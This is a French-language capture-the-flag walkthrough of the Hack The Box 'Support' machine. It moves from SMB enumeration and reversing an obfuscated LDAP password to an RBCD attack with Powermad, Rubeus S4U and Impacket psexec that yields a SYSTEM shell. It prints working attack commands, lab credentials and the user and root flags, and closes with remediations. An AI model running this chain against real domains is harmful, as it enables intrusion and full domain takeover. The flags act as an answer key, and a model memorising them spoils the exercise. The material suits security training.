# Hack The Box — Support

> **OS :** Windows
> **Service clé :** Active Directory (domaine `support.htb`)
> **Thème :** énumération SMB, reverse de binaire .NET, abus LDAP, Resource-Based Constrained Delegation (RBCD)

## Vue d'ensemble

Le chemin de compromission se décompose en deux temps :

1. **Accès initial** : un partage SMB accessible expose un outil interne (`UserInfo.exe`). Ce binaire .NET contient un mot de passe LDAP obfusqué que l'on récupère par reverse engineering. Ce compte permet d'interroger l'annuaire, où l'on découvre le mot de passe de l'utilisateur `support` dans le champ `info`. Ce dernier donne un accès WinRM.
2. **Escalade de privilèges** : l'utilisateur `support` appartient à un groupe disposant du droit `GenericAll` sur le contrôleur de domaine, et le domaine autorise la création de comptes machines. Cette combinaison rend possible une attaque **RBCD**, qui aboutit à un shell `NT AUTHORITY\SYSTEM`.

---

## 1. Reconnaissance

### 1.1 Scan des ports

On commence par énumérer les services exposés. Les ports ciblés correspondent aux services classiques d'un contrôleur de domaine Active Directory.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $nmap -p 53,88,135,139,389,445,464,593,636,3268,3269 -sC -sV 10.129.230.181 -Pn
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-16 20:27 UTC
Nmap scan report for 10.129.230.181
Host is up (0.025s latency).

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-02-16 19:28:02Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: -1h00m01s
| smb2-time: 
|   date: 2026-02-16T19:28:05
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 49.18 seconds
```

Le scan confirme un contrôleur de domaine Windows : Kerberos (88), LDAP (389/3268), DNS (53) et SMB (445). Le nom d'hôte est `DC` et le domaine est `support.htb`.

> **Note :** le champ LDAP affiche `support.htb0.` à cause d'un caractère parasite renvoyé par le service. Le domaine réel est bien `support.htb`.

### 1.2 Énumération SMB

Le port 445 étant ouvert, on liste les partages disponibles.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $smbclient -L //10.129.230.181
Password for [WORKGROUP\dashboard]:

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	support-tools   Disk      support staff tools
	SYSVOL          Disk      Logon server share 
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.230.181 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

En dehors des partages par défaut, un partage non standard attire l'attention : `support-tools`, décrit comme contenant les outils de l'équipe technique. On s'y connecte pour voir son contenu.

```bash
┌─[✗]─[dashboard@parrot]─[~]
└──╼ $smbclient -U "" //10.129.230.181/support-tools
Password for [WORKGROUP\]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Jul 20 17:01:06 2022
  ..                                  D        0  Sat May 28 11:18:25 2022
  7-ZipPortable_21.07.paf.exe         A  2880728  Sat May 28 11:19:19 2022
  npp.8.4.1.portable.x64.zip          A  5439245  Sat May 28 11:19:55 2022
  putty.exe                           A  1273576  Sat May 28 11:20:06 2022
  SysinternalsSuite.zip               A 48102161  Sat May 28 11:19:31 2022
  UserInfo.exe.zip                    A   277499  Wed Jul 20 17:01:07 2022
  windirstat1_1_2_setup.exe           A    79171  Sat May 28 11:20:17 2022
  WiresharkPortable64_3.6.5.paf.exe      A 44398000  Sat May 28 11:19:43 2022

		4026367 blocks of size 4096. 959278 blocks available
smb: \> get UserInfo.exe.zip
getting file \UserInfo.exe.zip of size 277499 as UserInfo.exe.zip (1375,6 KiloBytes/sec) (average 1375,6 KiloBytes/sec)
smb: \> 
```

La plupart des fichiers sont des utilitaires publics (7-Zip, PuTTY, Wireshark, etc.). En revanche, `UserInfo.exe.zip` est un outil maison : c'est lui qu'on récupère pour analyse.

### 1.3 Analyse du binaire `UserInfo.exe`

On décompresse l'archive.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $unzip UserInfo.exe.zip
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $ls
CommandLineParser.dll                                      Microsoft.Extensions.Logging.Abstractions.dll  System.Numerics.Vectors.dll                 UserInfo.exe.config
Microsoft.Bcl.AsyncInterfaces.dll                          My_walkthrough.md                              System.Runtime.CompilerServices.Unsafe.dll  UserInfo.exe.zip
Microsoft.Extensions.DependencyInjection.Abstractions.dll  System.Buffers.dll                             System.Threading.Tasks.Extensions.dll
Microsoft.Extensions.DependencyInjection.dll               System.Memory.dll                              UserInfo.exe
```

On obtient l'exécutable `UserInfo.exe` accompagné de ses dépendances (DLL). On identifie ensuite sa nature.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $file UserInfo.exe
UserInfo.exe: PE32 executable (console) Intel 80386 Mono/.Net assembly, for MS Windows, 3 sections
```

Il ne s'agit pas d'un exécutable natif mais d'une **assembly .NET**. La commande `strings` précise la version du framework.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $strings UserInfo.exe
<snip>
.NETFramework,Version=v4.8
FrameworkDisplayName
.NET Framework 4.8 
<snip>
```

Comme c'est du .NET (C#), on peut le décompiler proprement avec **dnSpy** sur une machine Windows pour lire directement le code source.

![Décompilation de UserInfo.exe dans dnSpy](images/dnspy-userinfo.png)

### 1.4 Extraction du mot de passe LDAP

Dans dnSpy, on repère la classe `Protected` chargée de fournir le mot de passe utilisé pour les requêtes LDAP.

```csharp
using System;
using System.Text;

namespace UserInfo.Services
{
	// Token: 0x02000006 RID: 6
	internal class Protected
	{
		// Token: 0x0600000F RID: 15 RVA: 0x00002118 File Offset: 0x00000318
		public static string getPassword()
		{
			byte[] array = Convert.FromBase64String(Protected.enc_password);
			byte[] array2 = array;
			for (int i = 0; i < array.Length; i++)
			{
				array2[i] = (array[i] ^ Protected.key[i % Protected.key.Length] ^ 223);
			}
			return Encoding.Default.GetString(array2);
		}

		// Token: 0x04000005 RID: 5
		private static string enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E";

		// Token: 0x04000006 RID: 6
		private static byte[] key = Encoding.ASCII.GetBytes("armando");
	}
}
```

Le mot de passe est protégé en trois étapes :

1. il est stocké encodé en **Base64** dans `enc_password` ;
2. une fois décodé en octets, chaque octet passe par un **XOR avec la clé `armando`** (appliquée en boucle) ;
3. puis par un **second XOR avec la valeur `223`**.

Il suffit de rejouer exactement ce traitement pour retrouver le mot de passe en clair. On écrit un petit script Python qui reproduit la logique de `getPassword()`.

```python
import base64

enc = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"
key = b"armando"

data = base64.b64decode(enc)

result = bytearray()

for i in range(len(data)):
    result.append(data[i] ^ key[i % len(key)] ^ 223)

print(result.decode())
```

Exécution :

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $python3 decode.py 
nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz
```

On dispose désormais du mot de passe du compte de service LDAP (utilisateur `ldap`).

### 1.5 Énumération LDAP : récupération du mot de passe de `support`

Avec ces identifiants, on interroge l'annuaire. L'objectif est d'inspecter les attributs du compte `support` repéré dans l'annuaire. L'attribut `info` (champ libre souvent oublié) contient parfois des données sensibles.

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $ldapsearch -x -H ldap://10.129.230.181 -D "ldap@support.htb" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "dc=support,dc=htb" "(sAMAccountName=support)" info
# extended LDIF
#
# LDAPv3
# base <dc=support,dc=htb> with scope subtree
# filter: (sAMAccountName=support)
# requesting: info 
#

# support, Users, support.htb
dn: CN=support,CN=Users,DC=support,DC=htb
info: Ironside47pleasure40Watchful

# search reference
ref: ldap://ForestDnsZones.support.htb/DC=ForestDnsZones,DC=support,DC=htb

# search reference
ref: ldap://DomainDnsZones.support.htb/DC=DomainDnsZones,DC=support,DC=htb

# search reference
ref: ldap://support.htb/CN=Configuration,DC=support,DC=htb

# search result
search: 2
result: 0 Success

# numResponses: 5
# numEntries: 1
# numReferences: 3
```

Le champ `info` révèle le mot de passe du compte `support` : `Ironside47pleasure40Watchful`.

### 1.6 Accès initial via WinRM

On vérifie que le service de gestion à distance (WinRM, port 5985) est accessible.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $nmap -p 5985 -sC -sV 10.129.230.181 -Pn
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-16 22:36 UTC
Nmap scan report for 10.129.230.181
Host is up (0.022s latency).

PORT     STATE SERVICE VERSION
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.44 seconds
```

Le port est ouvert. On se connecte avec `evil-winrm` et on récupère le flag utilisateur.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $evil-winrm -i 10.129.230.181 -u support -p Ironside47pleasure40Watchful
                                        
Evil-WinRM shell v3.7
                                        
Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\support\Documents> cat ..\Desktop\user.txt
18af5b226c745b8a60b9a490b977981e
```

> **Flag utilisateur :** `18af5b226c745b8a60b9a490b977981e`

---

## 2. Escalade de privilèges

### 2.1 Énumération du contexte

Une fois l'accès initial obtenu, on inspecte les privilèges et les groupes du compte `support`.

```bash
*Evil-WinRM* PS C:\Users\support\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

*Evil-WinRM* PS C:\Users\support\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                           Attributes
========================================== ================ ============================================= ==================================================
Everyone                                   Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
SUPPORT\Shared Support Accounts            Group            S-1-5-21-1677581083-3380853377-188903654-1103 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192
```

Deux éléments ressortent :

- le compte appartient au groupe `SUPPORT\Shared Support Accounts` ;
- le privilège `SeMachineAccountPrivilege` est activé, ce qui laisse supposer la possibilité de créer des comptes machines.

### 2.2 Cartographie avec BloodHound

On téléverse `SharpHound.exe` sur la cible, on lance la collecte, puis on importe le résultat dans BloodHound. L'analyse confirme deux faits décisifs :

- le groupe `Shared Support Accounts` dispose du droit **`GenericAll`** sur l'objet `DC.SUPPORT.HTB` (le contrôleur de domaine sur lequel on est connecté) ;
- le domaine autorise la création de comptes machines.

On vérifie ce second point avec l'attribut `ms-DS-MachineAccountQuota`.

```bash
*Evil-WinRM* PS C:\Users\support\Documents> Get-ADObject -Identity ((Get-ADDomain).distinguishedname) -Properties ms-DS-MachineAccountQuota


DistinguishedName         : DC=support,DC=htb
ms-DS-MachineAccountQuota : 10
Name                      : support
ObjectClass               : domainDNS
ObjectGUID                : 553cd9a3-86c4-4d64-9e85-5146a98c868e
```

La valeur `10` confirme que tout utilisateur authentifié peut créer jusqu'à dix comptes machines dans le domaine.

### 2.3 Principe de l'attaque RBCD

La combinaison « `GenericAll` sur le DC » + « création de comptes machines autorisée » permet une attaque **Resource-Based Constrained Delegation (RBCD)**.

> Référence : [HackTricks — Resource-based Constrained Delegation](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.html)

Le déroulé de l'attaque est le suivant :

1. créer un compte machine sur le domaine ;
2. configurer le DC pour qu'il autorise ce compte à agir en son nom (délégation) ;
3. via ce compte machine, demander des tickets Kerberos pour n'importe quel utilisateur (ici `Administrator`) ;
4. utiliser ces tickets pour s'authentifier (attaque **Pass-the-Ticket**).

Avant de commencer, on vérifie que l'attribut `msDS-AllowedToActOnBehalfOfOtherIdentity` du DC est bien vide (sinon on risquerait d'écraser une configuration existante).

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> upload "/home/dashboard/Desktop/Tools/PowerView.ps1"
*Evil-WinRM* PS C:\Users\support\Documents> import-module .\Powerview.ps1
*Evil-WinRM* PS C:\Users\support\Documents> Get-DomainComputer DC | select name, msds-allowedtoactonbehalfofotheridentity

name msds-allowedtoactonbehalfofotheridentity
---- ----------------------------------------
DC
```

L'attribut est vide : on peut procéder.

### 2.4 Étape 1 — Création du compte machine

On téléverse `Powermad.ps1` (création du compte machine) et `Rubeus.exe` (manipulation Kerberos).

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> upload "/home/dashboard/Desktop/Tools/Powermad.ps1"
*Evil-WinRM* PS C:\Users\support\Documents> upload "/home/dashboard/Desktop/Tools/Rubeus.exe"
```

On crée ensuite le compte machine `FAKE-COMP01`.

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> New-MachineAccount -MachineAccount FAKE-COMP01 -Password $(ConvertTo-SecureString 'Password123' -AsPlainText -Force)
[+] Machine account FAKE-COMP01 added
*Evil-WinRM* PS C:\Users\support\Documents> Get-ADComputer -identity FAKE-COMP01


DistinguishedName : CN=FAKE-COMP01,CN=Computers,DC=support,DC=htb
DNSHostName       : FAKE-COMP01.support.htb
Enabled           : True
Name              : FAKE-COMP01
ObjectClass       : computer
ObjectGUID        : 882e2292-7f34-433b-9e01-ef9eb3d20830
SamAccountName    : FAKE-COMP01$
SID               : S-1-5-21-1677581083-3380853377-188903654-6101
UserPrincipalName :
```

Le compte `FAKE-COMP01$` est bien créé dans le domaine.

### 2.5 Étape 2 — Configuration de la délégation

On configure le DC pour qu'il autorise `FAKE-COMP01$` à se faire déléguer des authentifications. Cela revient à renseigner l'attribut `PrincipalsAllowedToDelegateToAccount` sur l'objet `DC`.

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> Set-ADComputer -Identity DC -PrincipalsAllowedToDelegateToAccount FAKE-COMP01$
```

On vérifie que la modification a bien été appliquée.

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> Get-ADComputer -Identity DC -Properties PrincipalsAllowedToDelegateToAccount


DistinguishedName                    : CN=DC,OU=Domain Controllers,DC=support,DC=htb
DNSHostName                          : dc.support.htb
Enabled                              : True
Name                                 : DC
ObjectClass                          : computer
ObjectGUID                           : afa13f1c-0399-4f7e-863f-e9c3b94c4127
PrincipalsAllowedToDelegateToAccount : {CN=FAKE-COMP01,CN=Computers,DC=support,DC=htb}
SamAccountName                       : DC$
SID                                  : S-1-5-21-1677581083-3380853377-188903654-1000
UserPrincipalName                    :
```

Le DC fait désormais confiance à `FAKE-COMP01` pour la délégation.

### 2.6 Étape 3 — Attaque S4U avec Rubeus

L'attaque S4U (Service-for-User) va nous permettre d'obtenir un ticket de service pour l'utilisateur `Administrator`.

On a d'abord besoin du hash NTLM du compte machine créé.

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> .\Rubeus.exe hash /password:Password123 /user:FAKE-COMP01$ /domain:support.htb

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2


[*] Action: Calculate Password Hash(es)

[*] Input password             : Password123
[*] Input username             : FAKE-COMP01$
[*] Input domain               : support.htb
[*] Salt                       : SUPPORT.HTBhostfake-comp01.support.htb
[*]       rc4_hmac             : 58A478135A93AC3BF058A5EA0E8FDB71
[*]       aes128_cts_hmac_sha1 : 06C1EABAD3A21C24DF384247BC85C540
[*]       aes256_cts_hmac_sha1 : FF7BA224B544AA97002B2BEE94EADBA7855EF81A1E05B7EB33D4BCD55807FF53
[*]       des_cbc_md5          : 5B045E854358687C
```

Le hash qui nous intéresse est le `rc4_hmac` : `58A478135A93AC3BF058A5EA0E8FDB71`.

On lance ensuite la requête S4U en usurpant l'identité d'`Administrator` pour le service `cifs/dc.support.htb`. L'option `/ptt` injecte directement le ticket en mémoire.

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> .\rubeus.exe s4u /user:FAKE-COMP01$ /rc4:58A478135A93AC3BF058A5EA0E8FDB71 /impersonateuser:Administrator /msdsspn:cifs/dc.support.htb /domain:support.htb /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: S4U

[*] Using rc4_hmac hash: 58A478135A93AC3BF058A5EA0E8FDB71
[*] Building AS-REQ (w/ preauth) for: 'support.htb\FAKE-COMP01$'
[*] Using domain controller: ::1:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIFhDCCBYCgAwIBBaEDAgEWooIEmDCCBJRhggSQMIIEjKADAgEFoQ0bC1NVUFBPUlQuSFRCoiAwHqAD
<snip>Z3QbC3N1cHBvcnQuaHRi


[*] Action: S4U

[*] Building S4U2self request for: 'FAKE-COMP01$@SUPPORT.HTB'
[*] Using domain controller: dc.support.htb (::1)
[*] Sending S4U2self request to ::1:88
[+] S4U2self success!
[*] Got a TGS for 'Administrator' to 'FAKE-COMP01$@SUPPORT.HTB'
[*] base64(ticket.kirbi):

doIFrDCCB
<snip>
DBapxEYDzIwMjYwMjI0MTkxMDQwWqgNGwtTVVBQT1JULkhUQqkZMBegAwIBAaEQ
MA4bDEZBS0UtQ09NUDAxJA==

[*] Impersonating user 'Administrator' to target SPN 'cifs/dc.support.htb'
[*] Building S4U2proxy request for service: 'cifs/dc.support.htb'
[*] Using domain controller: dc.support.htb (::1)
[*] Sending S4U2proxy request to domain controller ::1:88
[+] S4U2proxy success!
[*] base64(ticket.kirbi) for SPN 'cifs/dc.support.htb':

doIG      <snip>jAyNjAyMTgwNTEwNDBapxEYDzIwMjYwMjI0MTkxMDQwWqgNGwtTVVBQT1JULkhUQqkhMB+gAwIBAqEY
      MBYbBGNpZnMbDmRjLnN1cHBvcnQuaHRi
[+] Ticket successfully imported!
```

Trois tickets sont générés. Celui qui nous intéresse est le **dernier** : le ticket de service `cifs/dc.support.htb` pour `Administrator`.

### 2.7 Étape 4 — Conversion du ticket (approche Impacket)

Plutôt que de réutiliser le ticket sous Windows, on le bascule vers un poste Linux pour utiliser Impacket. On copie la sortie Base64 du dernier ticket dans un fichier `ticket.kirbi.b64`, après avoir supprimé tous les espaces (par exemple avec [browserling.com/tools/remove-all-whitespace](https://www.browserling.com/tools/remove-all-whitespace)).

On décode le fichier en binaire `.kirbi`.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Support]
└──╼ $base64 -d ticket.kirbi.b64 > ticket.kirbi
```

On convertit ensuite le ticket au format `.ccache`, utilisable par Impacket.

```bash
(impacket) ┌─[dashboard@parrot]─[~/mes_venv/impacket]
└──╼ $./bin/ticketConverter.py ~/Desktop/Machines_htb/Dante_tracks/Support/ticket.kirbi ticket.ccache
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] converting kirbi to ccache...
[+] done
```

### 2.8 Étape 5 — Shell SYSTEM et flag root

On renseigne l'entrée DNS du DC dans `/etc/hosts`, on exporte le ticket via la variable `KRB5CCNAME`, puis on lance `psexec.py` en authentification Kerberos (`-k -no-pass`).

> **Note :** l'adresse IP a changé entre les deux phases (`10.129.230.181` → `10.129.10.195`) à la suite d'un redémarrage de la machine. C'est l'entrée `dc.support.htb` qui compte pour l'authentification Kerberos.

```bash
(impacket) ┌─[✗]─[dashboard@parrot]─[~/mes_venv/impacket]
└──╼ $echo "10.129.10.195 dc.support.htb" | sudo tee -a /etc/hosts 
[sudo] password for dashboard: 
10.129.10.195 dc.support.htb
(impacket) ┌─[✗]─[dashboard@parrot]─[~/mes_venv/impacket]
└──╼ $export KRB5CCNAME=ticket.ccache
(impacket) ┌─[✗]─[dashboard@parrot]─[~/mes_venv/impacket]
└──╼ $ ./bin/psexec.py SUPPORT.HTB/Administrator@dc.support.htb -k -no-pass
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on dc.support.htb.....
[*] Found writable share ADMIN$
[*] Uploading file dkDKXjhu.exe
[*] Opening SVCManager on dc.support.htb.....
[*] Creating service oqjs on dc.support.htb.....
[*] Starting service oqjs.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.20348.859]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32> type c:\users\Administrator\Desktop\root.txt
5f8fd3dce308332203f7ded727cadabf
```

On obtient un shell `NT AUTHORITY\SYSTEM` et le flag root.

> **Flag root :** `5f8fd3dce308332203f7ded727cadabf`

---

## Récapitulatif

| Phase | Technique | Résultat |
|-------|-----------|----------|
| Reconnaissance | Scan Nmap des services AD | Identification du DC `support.htb` |
| Énumération SMB | Partage `support-tools` en lecture | Récupération de `UserInfo.exe` |
| Reverse engineering | Décompilation .NET (dnSpy) + rejeu du déchiffrement en Python | Mot de passe du compte `ldap` |
| Énumération LDAP | `ldapsearch` sur l'attribut `info` | Mot de passe de `support` |
| Accès initial | `evil-winrm` | Shell `support` + flag utilisateur |
| Escalade | RBCD (`GenericAll` + `MachineAccountQuota`) | Shell SYSTEM + flag root |

## Remédiations

- Ne pas déposer d'outils internes contenant des secrets sur un partage SMB accessible en lecture. Un secret embarqué dans un binaire reste récupérable, même obfusqué.
- Ne jamais stocker de mot de passe en clair dans des attributs LDAP comme `info` ou `description`.
- Restreindre la valeur de `ms-DS-MachineAccountQuota` à `0` pour empêcher les utilisateurs non privilégiés de créer des comptes machines.
- Appliquer le principe du moindre privilège : aucun groupe d'utilisateurs standard ne devrait disposer de `GenericAll` sur un contrôleur de domaine.
